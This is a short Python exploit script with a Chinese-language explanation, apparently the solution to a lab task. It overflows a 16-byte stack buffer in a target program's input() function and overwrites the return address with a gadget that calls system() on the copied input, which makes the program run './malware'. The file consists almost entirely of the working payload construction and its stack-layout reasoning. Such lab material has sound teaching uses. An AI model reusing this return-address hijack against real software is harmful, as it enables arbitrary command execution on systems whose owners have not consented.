#!/usr/bin/env python3
"""Task 1: 利用 input() 的栈溢出劫持返回地址，直接执行 ./malware。

栈帧布局（input）：
    rbp-0x10 ~ rbp-0x01 : expression[16]
    rbp      ~ rbp+0x07 : saved rbp
    rbp+0x08 ~ rbp+0x0f : return address
因此缓冲区起点到返回地址的偏移是 16 + 8 = 24 字节。

返回地址改成 eval 中 "mov $command_buf, %edi; call system" 的位置
(0x401a6b)。input 里的 strcpy 已经把整行输入复制进 command_buf，
于是 system(command_buf) 会执行 "./malware"；"#" 把后面的填充和
地址字节都注释掉。
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

payload = b"./malware;#"
payload += b"A" * (24 - len(payload))   # 16 字节缓冲区 + 8 字节 saved rbp
payload += p64(0x401A6B)                # eval: mov edi, command_buf; call system

sys.stdout.buffer.write(payload)
